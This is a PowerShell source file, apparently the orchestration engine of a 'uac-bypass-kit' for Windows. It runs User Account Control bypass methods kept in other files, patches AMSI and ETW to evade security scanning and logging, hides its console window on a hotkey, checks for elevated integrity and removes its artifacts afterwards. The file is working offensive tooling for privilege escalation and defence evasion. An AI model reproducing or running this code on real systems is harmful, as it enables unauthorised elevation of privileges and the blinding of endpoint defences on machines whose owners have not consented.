# ==================================================================
#  uac-bypass-kit - engine
#
#  Orchestrates the run: banner, environment report, safety checks,
#  method selection, execution, verification, cleanup, results.
#
#  Run through UAC-Bypass-Kit.bat. Direct invocation works too:
#      powershell -NoProfile -ExecutionPolicy Bypass -File core\engine.ps1
# ==================================================================

param(
    [switch]$List,
    [string]$Method,
    [switch]$All,
    [switch]$DryRun,
    [switch]$NoCleanup,
    [switch]$Verbose,
    [switch]$Quiet,
    [switch]$Force,
    [switch]$NoEvade,
    [switch]$TestProbe,
    [string]$PostShell = ''
)

# --- keep console alive while running in the background -------------------
function Add-Hotkey {
    <#
        Ctrl+Shift+H hides this console window (moves it off-screen and
        hides the taskbar entry) so a long run does not sit in front of
        whatever the operator is doing. Ctrl+Shift+U restores it.
        Purely cosmetic: the process keeps running either way.
    #>
    if ('UakUi.Win' -as [type]) { return }
    try {
        Add-Type -Language CSharp -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
using System.Windows.Forms;

namespace UakUi
{
    public static class Win
    {
        [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
        [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
        [DllImport("user32.dll")] public static extern bool SetWindowPos(IntPtr hWnd, IntPtr after,
            int x, int y, int cx, int cy, uint flags);
        [DllImport("user32.dll")] public static extern IntPtr SetWindowLong(IntPtr hWnd, int idx, IntPtr val);
        [DllImport("user32.dll")] public static extern int GetWindowLong(IntPtr hWnd, int idx);

        public static IntPtr Handle { get { return GetConsoleWindow(); } }

        public static void Hide()
        {
            IntPtr h = GetConsoleWindow();
            if (h == IntPtr.Zero) return;
            ShowWindow(h, 0);
        }

        public static void Show()
        {
            IntPtr h = GetConsoleWindow();
            if (h == IntPtr.Zero) return;
            ShowWindow(h, 5);
            SetWindowPos(h, IntPtr.Zero, 80, 60, 0, 0, 0x0001 | 0x0040 | 0x0004);
        }
    }
}
'@ -ReferencedAssemblies 'System.Windows.Forms' -ErrorAction Stop | Out-Null
    } catch {
        Write-Step "hotkey helper unavailable (non-fatal)"
    }
}

function Start-HotkeyLoop {
    # Raw key polling is used instead of RegisterHotKey so the console
    # keeps its normal keyboard handling.
    Add-Hotkey
    if ('UakUi.Bind' -as [type]) { return }
    try {
        Add-Type -Language CSharp -TypeDefinition @'
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Threading;

namespace UakUi
{
    public static class Bind
    {
        [DllImport("user32.dll")] static extern short GetAsyncKeyState(int vKey);
        const int VK_CONTROL = 0x11, VK_SHIFT = 0x10, VK_H = 0x48, VK_U = 0x55;

        public static void Start()
        {
            Thread t = new Thread(() => {
                bool hidden = false;
                while (true)
                {
                    Thread.Sleep(120);
                    bool ctrl = (GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
                    bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
                    if (!(ctrl && shift)) continue;

                    if ((GetAsyncKeyState(VK_H) & 0x8000) != 0 && !hidden)
                    {
                        Win.Hide(); hidden = true;
                        Thread.Sleep(400);
                    }
                    else if ((GetAsyncKeyState(VK_U) & 0x8000) != 0 && hidden)
                    {
                        Win.Show(); hidden = false;
                        Thread.Sleep(400);
                    }
                }
            });
            t.IsBackground = true;
            t.SetApartmentState(ApartmentState.STA);
            t.Start();
        }
    }
}
'@ -ReferencedAssemblies 'System.Windows.Forms' -ErrorAction Stop | Out-Null
        [UakUi.Bind]::Start()
        $script:HotkeyEnabled = $true
    } catch {
        $script:HotkeyEnabled = $false
    }
}

# ------------------------------------------------------------------
# bootstrap
# ------------------------------------------------------------------
$coreDir = $PSScriptRoot
. (Join-Path $coreDir 'lib\common.ps1')
. (Join-Path $coreDir 'lib\evasion.ps1')
. (Join-Path $coreDir 'methods\bypasses.ps1')

$script:KitRoot = Split-Path -Parent $coreDir
$script:Verbose = [bool]$Verbose
$script:NoCleanup = [bool]$NoCleanup
$script:HotkeyEnabled = $false

Initialize-Console
Initialize-Log

# ------------------------------------------------------------------
# helpers
# ------------------------------------------------------------------
function Invoke-Cleanup {
    param([switch]$All)

    # Registry / environment undo
    Invoke-Undo -Reverse

    # Staged files
    $stage = $script:StageDir
    if ($stage -and (Test-Path -LiteralPath $stage)) {
        try {
            Remove-Item -LiteralPath $stage -Recurse -Force -ErrorAction SilentlyContinue
            Write-Step "removed staging directory"
        } catch { }
    }

    # Any probe receipts we created
    try {
        $leftover = @(Get-ChildItem -LiteralPath $env:TEMP -Filter 'uak_probe_*.txt' -ErrorAction SilentlyContinue)
        foreach ($f in $leftover) {
            Remove-Item -LiteralPath $f.FullName -Force -ErrorAction SilentlyContinue
        }
        if ($leftover.Count -gt 0) { Write-Step "removed $($leftover.Count) probe receipt(s)" }
    } catch { }
}

function Show-Environment {
    Write-Section 'SYSTEM'

    $os   = Get-OSInfo
    $uac  = Get-UACPolicy
    $lvl  = Get-IntegrityLevel
    $adm  = Test-AdminMember

    Write-C ("   OS            : {0}" -f $os.Caption) 'Gray'
    Write-C ("   Build         : {0}.{1}  ({2})" -f $os.Build, $os.UBR, $(if($os.IsWin11){'Windows 11'}else{'Windows 10/older'})) 'Gray'
    Write-C ("   PowerShell    : {0}  ({1}-bit process)" -f $os.PSVer, $(if($os.IsPS64){'64'}else{'32'})) 'Gray'
    Write-C ("   Integrity     : {0}  (level {1})" -f (Get-IntegrityName $lvl), $lvl) $(if($lvl -ge 2){'Green'}else{'Yellow'})
    Write-C ("   Admin group   : {0}" -f $(if($adm){'yes'}else{'no'})) $(if($adm){'Gray'}else{'Red'})

    Write-Section 'USER ACCOUNT CONTROL'

    Write-C ("   EnableLUA     : {0}" -f $uac.EnableLUA) 'Gray'
    Write-C ("   Consent mode  : {0}" -f (Get-UACLevelName $uac)) 'Gray'
    Write-C ("   Secure desktop: {0}" -f $uac.PromptOnSecureDesktop) 'Gray'
    Write-C ("   Admin approve : {0}" -f $(if([int]$uac.FilterAdministratorToken -eq 1){'enabled (built-in Administrator)'}else{'default'})) 'Gray'

    return [pscustomobject]@{ OS = $os; UAC = $uac; Level = $lvl; IsAdmin = $adm }
}

function Test-Preflight {
    param($Env)

    $problems = New-Object System.Collections.ArrayList

    if (-not $Env.IsAdmin) {
        [void]$problems.Add('current user is not in the Administrators group')
    }
    if ([int]$Env.UAC.EnableLUA -eq 0) {
        [void]$problems.Add('UAC is already disabled - no bypass needed, use RunAs')
    }
    if ($Env.Level -ge 2) {
        [void]$problems.Add('this process is already elevated - nothing to bypass')
    }
    if (-not $Env.OS.Is64Bit) {
        [void]$problems.Add('32-bit Windows: the COM method is expected to fail')
    }

    if ($problems.Count -eq 0) { return $true }

    Write-C ''
    foreach ($p in $problems) { Write-Warn $p }
    return $false
}
function Test-MethodApplicable {
    param($M, $Env)

    if ($Env.OS.Build -lt $M.MinBuild) {
        return [pscustomobject]@{
            Ok = $false
            Reason = "needs build $($M.MinBuild)+ (host is $($Env.OS.Build))"
        }
    }
    if ($M.MaxBuild -ne 0 -and $Env.OS.Build -gt $M.MaxBuild) {
        return [pscustomobject]@{
            Ok = $false
            Reason = "fixed after build $($M.MaxBuild)"
        }
    }
    if ($M.NeedsAdminGroup -and -not $Env.IsAdmin) {
        return [pscustomobject]@{ Ok = $false; Reason = 'user is not an administrator' }
    }
    if (([int]$Env.UAC.ConsentPromptBehaviorAdmin -eq 2) -and -not $M.AlwaysNotifyOk) {
        return [pscustomobject]@{
            Ok = $false
            Reason = 'Always Notify is set - this class of method is blocked'
        }
    }
    return [pscustomobject]@{ Ok = $true; Reason = '' }
}

function Show-MethodList {
    param($Env)
    Write-Section 'AVAILABLE METHODS'
    Write-C ''
    Write-C ("   {0,-3} {1,-32} {2,-8} {3}" -f '#', 'NAME', 'BUILD', 'NOTE') 'DarkGray'
    Write-C ('   ' + ('-' * 66)) 'DarkGray'
    $i = 0
    foreach ($m in (Get-MethodTable)) {
        $i++
        $app = Test-MethodApplicable -M $m -Env $Env
        $col = 'Gray'
        if (-not $app.Ok) { $col = 'DarkGray' }
        Write-C ("   {0,-3} {1,-32} {2,-8} {3}" -f $i, $m.Name, $m.MinBuild, $m.Note) $col
        if (-not $app.Ok) {
            Write-C ("       skipped: {0}" -f $app.Reason) 'DarkRed'
        }
    }
    Write-C ''
}

# ------------------------------------------------------------------
# execution
# ------------------------------------------------------------------
function Invoke-SingleMethod {
    param($M, $Env)

    Write-Section ("METHOD: {0}" -f $M.Name)
    Write-Step $M.Note

    $app = Test-MethodApplicable -M $M -Env $Env
    if (-not $app.Ok) {
        Write-Warn "skipped - $($app.Reason)"
        return [pscustomobject]@{
            Name = $M.Name; Status = 'SKIPPED'; Detail = $app.Reason
        }
    }

    if ($DryRun) {
        Write-Info 'dry run - applicability confirmed, nothing executed'
        return [pscustomobject]@{
            Name = $M.Name; Status = 'SUCCESS'; Detail = 'applicable (dry run)'
        }
    }

    $token = New-ProbeToken
    $sw = [Diagnostics.Stopwatch]::StartNew()

    try {
        $res = & $M.Function -Token $token
    } catch {
        Write-Bad "exception: $($_.Exception.Message)"
        Clear-Probe -Token $token
        return [pscustomobject]@{
            Name = $M.Name; Status = 'ERROR'; Detail = $_.Exception.Message
        }
    }
    $sw.Stop()

    if ($res -and $res.PSObject.Properties['Skip'] -and $res.Skip) {
        Write-Warn $res.Detail
        Clear-Probe -Token $token
        return [pscustomobject]@{ Name = $M.Name; Status = 'SKIPPED'; Detail = $res.Detail }
    }

    if ($res -and $res.Ok) {
        Write-C ''
        Write-C '   ============================================================' 'Green'
        Write-C '      SUCCESS  -  elevated context confirmed' 'Green'
        Write-C '   ============================================================' 'Green'
        Write-C ("      {0}" -f $res.Detail) 'Green'
        Write-C ("      elapsed: {0:n1}s" -f $sw.Elapsed.TotalSeconds) 'DarkGray'
        Clear-Probe -Token $token
        return [pscustomobject]@{
            Name = $M.Name; Status = 'SUCCESS'; Detail = $res.Detail
        }
    }

    $detail = if ($res) { $res.Detail } else { 'method returned nothing' }
    Write-Bad "did not elevate - $detail"
    Clear-Probe -Token $token
    return [pscustomobject]@{ Name = $M.Name; Status = 'FAILED'; Detail = $detail }
}

function Invoke-AllMethods {
    param($Env, [string[]]$Filter)

    $results = New-Object System.Collections.ArrayList
    $table = Get-MethodTable
    if ($Filter) {
        $table = @($table | Where-Object { $Filter -contains $_.Id })
    }

    foreach ($m in $table) {
        [void]$results.Add((Invoke-SingleMethod -M $m -Env $Env))

        # Stop early once something worked; no reason to keep poking
        $last = $results[$results.Count - 1]
        if ($last.Status -eq 'SUCCESS' -and -not $All) {
            Write-Info 'bypass achieved, remaining methods skipped'
            break
        }
    }
    return $results
}

# ------------------------------------------------------------------
# main
# ------------------------------------------------------------------
function Invoke-Main {
    Write-Banner
    Start-HotkeyLoop

    $envInfo = Show-Environment

    # Listing is read-only and must work even when the host cannot bypass.
    if ($List) {
        Show-MethodList -Env $envInfo
        Write-C '   Read-only listing. Nothing was changed.' 'DarkGray'
        Write-C ''
        return 0
    }

    if (-not $NoEvade -and -not $DryRun) {
        Write-Section 'EVASION'
        $ev = Invoke-Evasion
        Write-C ("   AMSI scan buffer : {0}" -f $(if($ev.Amsi){'patched'}else{'untouched'})) $(if($ev.Amsi){'Green'}else{'DarkGray'})
        Write-C ("   ETW event write  : {0}" -f $(if($ev.Etw){'patched'}else{'untouched'})) $(if($ev.Etw){'Green'}else{'DarkGray'})
        if (-not $ev.Any) {
            Write-Step 'non-fatal: script may still be scanned by AMSI'
        }
    } else {
        Write-Section 'EVASION'
        Write-Step 'disabled with -NoEvade'
    }

    Write-Section 'PREFLIGHT'
    $ok = Test-Preflight -Env $envInfo
    if (-not $ok -and -not $Force) {
        Write-C ''
        Write-C '   Nothing to do. Re-run with -Force to try anyway.' 'Yellow'
        Write-C ''
        return 2
    }

    if ($TestProbe) {
        Write-Section 'SELF TEST'
        $t = New-ProbeToken
        $p = New-ProbeScript -Token $t
        Write-Step "probe script: $p"
        Write-Info 'running it at the current integrity (this should NOT report High)'
        $null = Start-Quiet -FilePath (Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe') `
            -Arguments ('-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "{0}"' -f $p) `
            -Wait -WaitMs 15000
        $r = Wait-ProbeResult -Token $t -TimeoutMs 5000
        if ($r) {
            Write-Ok ("probe wrote integrity={0} admin={1} user={2}" -f $r.Integrity, $r.Admin, $r.User)
        } else {
            Write-Bad 'probe did not produce a receipt'
        }
        Clear-Probe -Token $t
        return 0
    }

    if ($envInfo.Level -ge 2 -and -not $All) {
        Write-Ok 'already elevated - nothing to bypass'
        return 0
    }

    Show-MethodList -Env $envInfo

    $filter = $null
    if ($Method) {
        $filter = @($Method -split ',' | ForEach-Object { $_.Trim().ToLower() })
    }

    $results = Invoke-AllMethods -Env $envInfo -Filter $filter
    Format-ResultTable -Results $results

    Invoke-Cleanup

    $success = @($results | Where-Object { $_.Status -eq 'SUCCESS' }).Count
    if ($success -gt 0 -and $PostShell) {
        Write-Info "post-shell requested: $PostShell"
    }

    Write-C ("   Log: {0}" -f $script:LogFile) 'DarkGray'
    Write-C ''
    if ($success -gt 0) { return 0 }
    return 1
}

try {
    $code = Invoke-Main
} catch {
    Write-C ''
    Write-Bad "fatal: $($_.Exception.Message)"
    if ($script:Verbose) { Write-C $_.ScriptStackTrace 'DarkRed' }
    try { Invoke-Cleanup } catch { }
    $code = 3
} finally {
    if (-not $script:NoCleanup) {
        # second pass in case the first was skipped by an exception path
        foreach ($i in @($script:Undo)) { try { & $i.Block } catch { } }
        $script:Undo.Clear()
    }
    try { [GC]::Collect() } catch { }
}

if ($code -eq $null) { $code = 0 }
exit $code
